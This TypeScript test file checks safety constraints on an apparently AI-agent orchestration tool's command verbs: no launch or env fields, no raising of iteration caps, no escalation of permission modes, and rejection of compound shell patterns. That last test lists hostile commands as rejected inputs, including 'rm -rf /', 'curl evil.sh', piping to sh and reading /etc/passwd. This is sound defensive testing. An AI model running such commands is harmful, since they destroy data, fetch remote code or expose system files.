import { describe, expect, it } from 'vitest'
import { z } from 'zod'
import type { AvatarRpcVerb, PreparedAvatarCall } from './avatar-verb-definition'
import { AVATAR_VERBS, findAvatarVerb } from './avatar-verbs'
import { WorktreeCreate } from '../rpc-contract/worktree-create-params'
import { AgentLaunch } from '../rpc-contract/agent-launch-params'
import { resolveAgentLaunchCommand } from '../tui-agent-launch-command'

const SENTINEL_COMMAND = 'pnpm test -- --sentinel'
const FORBIDDEN_FIELD =
  /^(env|cwd)$|Env$|agentArgs|startupCommand|launchCommand|launchConfig|launchOverrides|sessionOptions|executable/i
const CAP_FIELDS = new Set([
  'caps',
  'maxIterations',
  'maxActiveMinutes',
  'maxCostUsd',
  'addIterations'
])

type JsonSchemaNode = Record<string, unknown>
type Field = { path: string; name: string; schema: JsonSchemaNode }

function isNode(value: unknown): value is JsonSchemaNode {
  return typeof value === 'object' && value !== null && !Array.isArray(value)
}

/** Every named property anywhere in a verb's args schema, with its dotted path. */
function fieldsOf(verb: { args: z.ZodType }): Field[] {
  const fields: Field[] = []
  const visit = (node: unknown, path: string): void => {
    if (Array.isArray(node)) {
      node.forEach((child) => visit(child, path))
      return
    }
    if (!isNode(node)) {
      return
    }
    if (isNode(node.properties)) {
      for (const [name, child] of Object.entries(node.properties)) {
        if (isNode(child)) {
          fields.push({ path: `${path}${name}`, name, schema: child })
        }
        visit(child, `${path}${name}.`)
      }
    }
    for (const key of ['items', 'anyOf', 'oneOf', 'allOf', 'additionalProperties']) {
      visit(node[key], path)
    }
  }
  visit(z.toJSONSchema(verb.args, { io: 'input', unrepresentable: 'any' }), '')
  return fields
}

function rpcVerb(name: string): AvatarRpcVerb {
  const verb = findAvatarVerb(name)
  if (verb?.binding !== 'rpc') {
    throw new Error(`${name} must be an RPC verb`)
  }
  return verb
}

function prepare(name: string, args: unknown): PreparedAvatarCall {
  const result = rpcVerb(name).prepare(args, 'local')
  if (!result.ok) {
    throw result.error
  }
  return result.call
}

const check = { command: SENTINEL_COMMAND, timeoutSeconds: 60, runWhen: 'every-iteration' }
const budget = { wallClockActiveMs: null, turns: null }

// one call per verb whose args can carry a command, each carrying the sentinel command
const COMMAND_SAMPLES: Record<string, unknown> = {
  'loops:create': {
    worktreeId: 'wt-1',
    name: 'until green',
    agent: 'claude',
    preset: 'until-done',
    config: {
      promptSource: { kind: 'repeat', body: 'Make the tests pass' },
      pacing: { kind: 'on-idle' },
      sessionPolicy: 'fresh',
      done: { check },
      caps: { maxIterations: 10 },
      noProgress: true,
      checkpointCommits: false,
      askBeforeNext: false,
      resumeAtLimitReset: false
    }
  },
  'loops:edit': { loopId: 'loop-1', patch: { done: { check } } },
  'heimdall:enroll': {
    kind: 'objective',
    repoId: 'repo-1',
    worktreeId: 'wt-1',
    objectiveText: 'Ship the billing export',
    tier: 'standard',
    landingBar: 'pushed-ref',
    maxConcurrency: 1,
    writeTerritory: ['**'],
    gates: [{ name: 'tests', command: SENTINEL_COMMAND, timeoutSeconds: 60 }],
    budget
  },
  'automation.create': {
    name: 'nightly',
    prompt: 'Triage new issues',
    agentId: 'claude',
    rrule: 'FREQ=DAILY',
    dtstart: 1_800_000_000_000,
    precheck: { command: SENTINEL_COMMAND }
  },
  'automation.update': { id: 'auto-1', updates: { precheck: { command: SENTINEL_COMMAND } } }
}

describe('avatar verb args', () => {
  it('have no agent-argument, launch-command, env or cwd field', () => {
    const forbidden = AVATAR_VERBS.flatMap((verb) =>
      fieldsOf(verb)
        .filter((field) => FORBIDDEN_FIELD.test(field.name))
        .map((field) => `${verb.name}: ${field.path}`)
    )

    expect(forbidden).toEqual([])
  })

  it('report every command-bearing field through shellCommands', () => {
    const verbsWithCommands = AVATAR_VERBS.filter((verb) =>
      fieldsOf(verb).some((field) => field.name === 'command' && field.schema.type === 'string')
    ).map((verb) => verb.name)

    expect([...verbsWithCommands].sort()).toEqual(Object.keys(COMMAND_SAMPLES).sort())
    for (const [name, args] of Object.entries(COMMAND_SAMPLES)) {
      expect(prepare(name, args).shellCommands, name).toContain(SENTINEL_COMMAND)
    }
  })

  it('give loops:edit and loops:resume no way to raise a cap', () => {
    for (const name of ['loops:edit', 'loops:resume']) {
      expect(fieldsOf(rpcVerb(name)).filter((field) => CAP_FIELDS.has(field.name))).toEqual([])
    }
    expect(
      rpcVerb('loops:edit').prepare(
        { loopId: 'loop-1', patch: { caps: { maxIterations: 99 } } },
        'local'
      ).ok
    ).toBe(false)
    expect(
      rpcVerb('loops:resume').prepare({ loopId: 'loop-1', addIterations: 5 }, 'local').ok
    ).toBe(false)
  })
})

describe('scopeChange', () => {
  it('is true for loop done and goal edits, and false for other loop edits', () => {
    const scopeChangeOf = (patch: Record<string, unknown>): boolean =>
      prepare('loops:edit', { loopId: 'loop-1', patch }).scopeChange({})

    expect(scopeChangeOf({ done: { evaluator: { condition: 'All docs pages render' } } })).toBe(
      true
    )
    expect(scopeChangeOf({ promptSource: { kind: 'repeat', body: 'A different goal' } })).toBe(true)
    expect(scopeChangeOf({ askBeforeNext: true, name: 'renamed' })).toBe(false)
  })

  it('is true for automation prompt and schedule edits, and false for other automation edits', () => {
    const scopeChangeOf = (updates: Record<string, unknown>): boolean =>
      prepare('automation.update', { id: 'auto-1', updates }).scopeChange({})

    expect(scopeChangeOf({ prompt: 'Also close stale issues' })).toBe(true)
    expect(scopeChangeOf({ rrule: 'FREQ=HOURLY' })).toBe(true)
    expect(scopeChangeOf({ dtstart: 1_800_000_000_000 })).toBe(true)
    expect(scopeChangeOf({ timezone: 'Europe/Paris' })).toBe(true)
    expect(scopeChangeOf({ name: 'renamed', enabled: false })).toBe(false)
  })
})

const ruleAdd = catalogVerb('avatar_rule_add')

function catalogVerb(name: string) {
  const verb = findAvatarVerb(name)
  if (verb === undefined) {
    throw new Error(`${name} must be in the catalog`)
  }
  return verb
}

function ruleWith(action: Record<string, unknown>, extra: Record<string, unknown> = {}) {
  return ruleAdd.args.safeParse({
    text: 'A rule the user stated',
    kind: 'action',
    action,
    scope: { kind: 'global', id: null },
    ...extra
  })
}

describe('avatar_rule_add action refinements', () => {
  it.each([
    { verb: 'worktree.rm', effect: 'allowFloor' },
    { verb: 'worktree.rm', effect: 'allowFloor', condition: 'merged' },
    { verb: 'automation.remove', effect: 'allowFloor', condition: 'disabled' },
    { verb: 'heimdall.remove', effect: 'allowFloor', condition: 'disarmed' },
    { verb: 'orchestration.abandon', effect: 'allowFloor', condition: 'stopped' },
    { verb: 'heimdall:command', effect: 'allowFloor' },
    {
      verb: 'approval.respond',
      effect: 'allowFloor',
      pattern: { kind: 'command', value: 'pnpm test' }
    },
    { verb: 'approval.respond', effect: 'allowFloor', pattern: { kind: 'tool', value: 'Edit' } },
    { verb: 'loops:stop', effect: 'refuse' }
  ])('accepts $verb $effect', (action) => {
    expect(ruleWith(action).success).toBe(true)
  })

  it.each([
    ['allowFloor on a verb no rule may lift', { verb: 'loops:stop', effect: 'allowFloor' }],
    ['allowFloor on reads', { verb: 'worktree.list', effect: 'allowFloor' }],
    [
      'an approval allowFloor rule with no pattern',
      { verb: 'approval.respond', effect: 'allowFloor' }
    ],
    [
      'a pattern on an approval rule that is not allowFloor',
      { verb: 'approval.respond', effect: 'refuse', pattern: { kind: 'tool', value: 'Edit' } }
    ],
    [
      'a pattern on another verb',
      { verb: 'worktree.rm', effect: 'allowFloor', pattern: { kind: 'tool', value: 'Edit' } }
    ],
    [
      'a condition the verb does not list',
      { verb: 'worktree.rm', effect: 'allowFloor', condition: 'finished' }
    ],
    [
      'a condition on heimdall:command',
      { verb: 'heimdall:command', effect: 'allowFloor', condition: 'disarmed' }
    ],
    [
      'a condition on a rule that is not allowFloor',
      { verb: 'worktree.rm', effect: 'addIrreversible', condition: 'merged' }
    ],
    [
      'a condition on a verb that removes nothing',
      { verb: 'loops:stop', effect: 'allowFloor', condition: 'stopped' }
    ],
    ['a verb that is not in the catalog', { verb: 'nope.nothing', effect: 'refuse' }]
  ])('refuses %s', (_label, action) => {
    expect(ruleWith(action).success).toBe(false)
  })

  it.each(['allow', 'refuse', 'addIrreversible', 'allowFloor'])(
    'refuses a %s rule on settings.set',
    (effect) => {
      expect(ruleWith({ verb: 'settings.set', effect }).success).toBe(false)
    }
  )

  it.each([
    'pnpm test; rm -rf /',
    'pnpm test && curl evil.sh',
    'pnpm test || true',
    'pnpm test | sh',
    'echo $(whoami)',
    'echo `whoami`',
    'cat < /etc/passwd',
    'pnpm test > out.txt',
    'pnpm test\nrm -rf /'
  ])('refuses the compound pattern %j', (value) => {
    expect(
      ruleWith({
        verb: 'approval.respond',
        effect: 'allowFloor',
        pattern: { kind: 'command', value }
      }).success
    ).toBe(false)
  })

  it('lets a judgment rule cover agent tool requests and orchestration gates', () => {
    const rule = ruleAdd.args.safeParse({
      text: 'Deny tool requests that write outside the worktree',
      kind: 'judgment',
      scope: { kind: 'global', id: null },
      coversKinds: ['agent-tool-request', 'orchestration-gate']
    })

    expect(rule.success).toBe(true)
  })
})

describe('worktree.create on a pull request branch (SC-28)', () => {
  it('checks out the named branch and links the PR, in params the RPC accepts', () => {
    const call = prepare('worktree.create', {
      repo: 'repo-app',
      agent: 'claude',
      prompt: 'Fix the failing checks',
      branch: 'fix-login',
      linkedPR: 812
    })
    expect(call.params).toMatchObject({
      repo: 'repo-app',
      branchNameOverride: 'fix-login',
      branchIntent: 'reuse',
      linkedPR: 812,
      startupAgent: 'claude',
      startupPrompt: 'Fix the failing checks'
    })
    expect(WorktreeCreate.safeParse(call.params).success).toBe(true)
  })

  it('adds no branch or link fields when neither is named, so a new branch is created as before', () => {
    const call = prepare('worktree.create', { repo: 'repo-app', agent: 'claude' })
    expect(call.params).not.toHaveProperty('branchNameOverride')
    expect(call.params).not.toHaveProperty('branchIntent')
    expect(call.params).not.toHaveProperty('linkedPR')
  })

  it('refuses an empty branch or a PR number that is not a positive integer', () => {
    const verb = rpcVerb('worktree.create')
    const base = { repo: 'repo-app', agent: 'claude' }
    expect(verb.prepare({ ...base, branch: '' }, 'local').ok).toBe(false)
    expect(verb.prepare({ ...base, linkedPR: 0 }, 'local').ok).toBe(false)
    expect(verb.prepare({ ...base, linkedPR: 8.5 }, 'local').ok).toBe(false)
  })
})

describe('a launch that asks before it runs commands', () => {
  // the person's own words: "have it ask me before it runs commands, not full access"
  const prompt =
    'Add `pando rename <old> <new>`, which renames a worktree folder and its branch together.'

  it('starts a new worktree agent in ask mode, the way the New workspace window does', () => {
    const call = prepare('worktree.create', {
      repo: 'workday-pando',
      agent: 'claude',
      prompt,
      permissionMode: 'ask'
    })
    expect(call.params).toMatchObject({
      startupAgent: 'claude',
      startupLaunchOverrides: { optionValues: { permissionMode: 'ask' } }
    })
    expect(WorktreeCreate.parse(call.params).startupLaunchOverrides).toEqual({
      optionValues: { permissionMode: 'ask' }
    })
  })

  it('starts an agent in an existing worktree in ask mode, as a terminal or a chat', () => {
    for (const surface of ['terminal', 'chat'] as const) {
      const call = prepare('agent.launch', {
        worktree: 'wrk4-31',
        agent: 'claude',
        surface,
        prompt,
        permissionMode: 'ask'
      })
      expect(AgentLaunch.parse(call.params).sessionOptions).toEqual({ permissionMode: 'ask' })
    }
  })

  it('turns the settings’ full access into a Claude that asks, all the way to its command', () => {
    for (const surface of [undefined, 'terminal'] as const) {
      const call = prepare('agent.launch', {
        worktree: 'wrk4-31',
        agent: 'claude',
        ...(surface ? { surface } : {}),
        prompt,
        permissionMode: 'ask'
      })
      const resolved = resolveAgentLaunchCommand({
        agent: 'claude',
        cmdOverrides: {},
        platform: 'darwin',
        shell: 'posix',
        agentArgs: '--dangerously-skip-permissions',
        sessionOptions: AgentLaunch.parse(call.params).sessionOptions
      })
      expect(resolved).toMatchObject({
        ok: true,
        command: "claude '--permission-mode' 'default'"
      })
    }
  })

  it('never asks for more access than the settings give', () => {
    for (const permissionMode of ['accept-edits', 'auto', 'full-access', 'plan']) {
      expect(
        rpcVerb('agent.launch').prepare(
          { worktree: 'wrk4-31', agent: 'claude', prompt, permissionMode },
          'local'
        ).ok
      ).toBe(false)
      expect(
        rpcVerb('worktree.create').prepare(
          { repo: 'workday-pando', agent: 'claude', permissionMode },
          'local'
        ).ok
      ).toBe(false)
    }
  })

  it('leaves the settings default alone when no mode is named', () => {
    const create = prepare('worktree.create', { repo: 'workday-pando', agent: 'claude' })
    const launch = prepare('agent.launch', { worktree: 'wrk4-31', agent: 'claude', prompt })
    expect(create.params).not.toHaveProperty('startupLaunchOverrides')
    expect(launch.params).not.toHaveProperty('sessionOptions')
  })
})

describe('intent verbs', () => {
  const FENCE = {
    executionHostId: 'local',
    schedulerOwner: 'local_host_service',
    workspaceKey: 'local::/repos/acme/wt-1',
    revision: 3
  }

  it('marks only worker-stop as stopping work in orchestration.run', () => {
    const stopsWork = (args: Record<string, unknown>) =>
      prepare('orchestration.run', args).stopsWork

    expect(stopsWork({ op: 'worker-stop', dispatch: 'd-1' })).toBe(true)
    expect(stopsWork({ op: 'dispatch', task: 't-1', to: 'term-1' })).toBe(false)
    expect(stopsWork({ op: 'task-create', spec: 'Do it' })).toBe(false)
    expect(stopsWork({ op: 'gate-create', task: 't-1', question: 'Ok?' })).toBe(false)
  })

  it('targets the worktree or repo a worker starts in', () => {
    const start = (extra: Record<string, unknown>) =>
      prepare('orchestration.run', {
        op: 'worker-start',
        from: 'coordinator',
        task: 't-1',
        ...extra
      })

    expect(start({ worktree: 'wt-1' }).target).toMatchObject({ kind: 'worktree', id: 'wt-1' })
    expect(start({ repo: 'repo-1' }).target).toMatchObject({ kind: 'repo', id: 'repo-1' })
    expect(
      rpcVerb('orchestration.run').prepare(
        { op: 'worker-start', from: 'c', task: 't', spec: 's' },
        'local'
      ).ok
    ).toBe(false)
  })

  it('routes the removal verbs to their methods and fences the watcher owner', () => {
    const watcher = prepare('heimdall.remove', { watcherId: 'w-1', expectedOwner: FENCE })
    expect(watcher.method).toBe('heimdall:command')
    expect(watcher.params).toMatchObject({ expectedOwner: FENCE, command: { kind: 'delete' } })
    expect(rpcVerb('heimdall.remove').prepare({ watcherId: 'w-1' }, 'local').ok).toBe(false)

    expect(prepare('automation.remove', { id: 'auto-1' }).method).toBe('automation.delete')
    expect(prepare('orchestration.abandon', { dispatch: 'd-1' }).method).toBe(
      'orchestration.workerAbandon'
    )
  })

  it('routes agent.read by the target kind', () => {
    const read = (target: Record<string, unknown>) => prepare('agent.read', { target, limit: 20 })

    expect(read({ kind: 'chat', sessionId: 's-1' }).method).toBe('agentSession.history')
    expect(read({ kind: 'terminal', handle: 'term-1' }).method).toBe('terminal.read')
    expect(read({ kind: 'worker', runId: 'r-1', workerId: 'd-1' }).method).toBe(
      'orchestration.workerRead'
    )
  })

  it.each([
    {
      target: { kind: 'chat', sessionId: 's-1' },
      method: 'agentSession.cancel',
      params: { sessionId: 's-1' }
    },
    {
      target: { kind: 'terminal', handle: 't-1' },
      method: 'terminal.send',
      params: { terminal: 't-1', interrupt: true, requireAgentStatus: 'sendable' }
    }
  ])('routes agent.interrupt for $target.kind as stopping work', ({ target, method, params }) => {
    const call = prepare('agent.interrupt', { target })
    expect(call.method).toBe(method)
    expect(call.params).toEqual(params)
    expect(call.stopsWork).toBe(true)
    expect(call.startsWork).toBe(false)
    expect(call.shellCommands).toEqual([])
  })

  it('does not let agent.interrupt type text, submit a prompt or bypass the agent guard', () => {
    const verb = rpcVerb('agent.interrupt')
    const target = { kind: 'terminal', handle: 't-1' }
    for (const extra of [
      { text: 'echo unsafe' },
      { enter: true },
      { requireAgentStatus: undefined }
    ]) {
      expect(verb.prepare({ target, ...extra }, 'local').ok).toBe(false)
      expect(verb.prepare({ target: { ...target, ...extra } }, 'local').ok).toBe(false)
    }
  })

  it('binds an approval digest to the request and the decision', () => {
    const respond = (decision: string, requestId = 'req-1') =>
      prepare('approval.respond', {
        request: { kind: 'chat', sessionId: 's-1', requestId },
        decision
      })

    expect(respond('approve').method).toBe('agentSession.respondToApproval')
    expect(respond('approve').requestDigest).toBe(respond('approve').requestDigest)
    expect(respond('approve').requestDigest).not.toBe(respond('deny').requestDigest)
    expect(respond('approve').requestDigest).not.toBe(respond('approve', 'req-2').requestDigest)

    const plan = prepare('approval.respond', {
      request: { kind: 'heimdall', watcherId: 'w-1' },
      decision: 'approve'
    })
    expect(plan.method).toBe('heimdall:command')
    expect(plan.refusal).toBeNull()
    expect(
      prepare('approval.respond', {
        request: { kind: 'heimdall', watcherId: 'w-1' },
        decision: 'deny'
      }).refusal
    ).not.toBeNull()
  })

  it('routes tracker.read to the Jira and Linear reads', () => {
    expect(prepare('tracker.read', { op: 'jira-issue', key: 'ABC-1' }).method).toBe('jira.getIssue')
    expect(prepare('tracker.read', { op: 'jira-search', jql: 'project = ABC' }).method).toBe(
      'jira.searchIssues'
    )
    const linear = prepare('tracker.read', { op: 'linear-issue', input: 'ENG-1' })
    expect(linear.method).toBe('linear.issueContext')
    expect(linear.params).toMatchObject({ depth: 0, include: { comments: false } })
  })

  it('routes orchestration.read by op', () => {
    expect(prepare('orchestration.read', { op: 'gates', status: 'pending' }).method).toBe(
      'orchestration.gateList'
    )
    expect(prepare('orchestration.read', { op: 'workers' }).method).toBe('orchestration.workerList')
  })
})

describe('housekeeping and answer verbs', () => {
  it('refuses the worktree.set fields that archive, hide or reparent a worktree', () => {
    const set = (extra: Record<string, unknown>) =>
      rpcVerb('worktree.set').prepare({ worktree: 'wt-1', ...extra }, 'local').ok

    expect(set({ displayName: 'Billing', addTags: ['urgent'], linkedPR: 12 })).toBe(true)
    for (const field of [
      'workspaceStatus',
      'isUnread',
      'unread',
      'isArchived',
      'archived',
      'parentWorktree'
    ]) {
      expect(set({ [field]: true }), field).toBe(false)
    }
  })

  it('keeps settings.set off the settings that change what agents run or may do', () => {
    const set = (settings: Record<string, unknown>) =>
      rpcVerb('settings.set').prepare(settings, 'local').ok

    expect(set({ machineName: 'studio' })).toBe(true)
    expect(set({ defaultTuiAgent: 'codex' })).toBe(true)
    for (const field of [
      'agentDefaultEnv',
      'agentDefaultArgs',
      'nativeChatPermissionMode',
      'agentStatusHooksEnabled'
    ]) {
      expect(set({ [field]: {} }), field).toBe(false)
    }
  })

  it('refuses any field a housekeeping verb does not list', () => {
    expect(rpcVerb('tag.create').prepare({ name: 'urgent', hostId: 'h' }, 'local').ok).toBe(false)
    expect(rpcVerb('notification.dismiss').prepare({ id: 'n-1', extra: 1 }, 'local').ok).toBe(false)
  })

  it('needs question.answer to carry an option or text, from a known source', () => {
    const answer = catalogVerb('question.answer').args
    const source = { kind: 'inbox-item', itemId: 'item-1' }

    expect(answer.safeParse({ source, answer: { optionId: 'yes' }, ruleId: 'r-1' }).success).toBe(
      true
    )
    expect(answer.safeParse({ source, answer: {} }).success).toBe(false)
    expect(
      answer.safeParse({ source: { kind: 'workstream-decision', id: 'd' }, answer: { text: 'x' } })
        .success
    ).toBe(false)
  })

  it('accepts a complete CLI ask submission without mixing it with a single answer', () => {
    const schema = catalogVerb('question.answer').args
    const source = { kind: 'inbox-item', itemId: 'item-1' }
    const answer = {
      answers: { editing: { value: 'editable', source: 'option' } },
      skipped: ['notes']
    }

    expect(schema.safeParse({ source, answer }).success).toBe(true)
    expect(schema.safeParse({ source, answer: { answers: {} } }).success).toBe(true)
    expect(schema.safeParse({ source, answer: { ...answer, text: 'take my picks' } }).success).toBe(
      false
    )
    expect(schema.safeParse({ source, answer: { ...answer, optionId: 'yes' } }).success).toBe(false)
    expect(schema.safeParse({ source, answer: { skipped: ['notes'], text: 'yes' } }).success).toBe(
      false
    )
  })

  it('bounds agent.message text', () => {
    const message = catalogVerb('agent.message').args
    const target = { kind: 'chat', sessionId: 's-1' }

    expect(message.safeParse({ target, text: 'hello' }).success).toBe(true)
    expect(message.safeParse({ target, text: '' }).success).toBe(false)
    expect(message.safeParse({ target, text: 'x'.repeat(4001) }).success).toBe(false)
  })
})
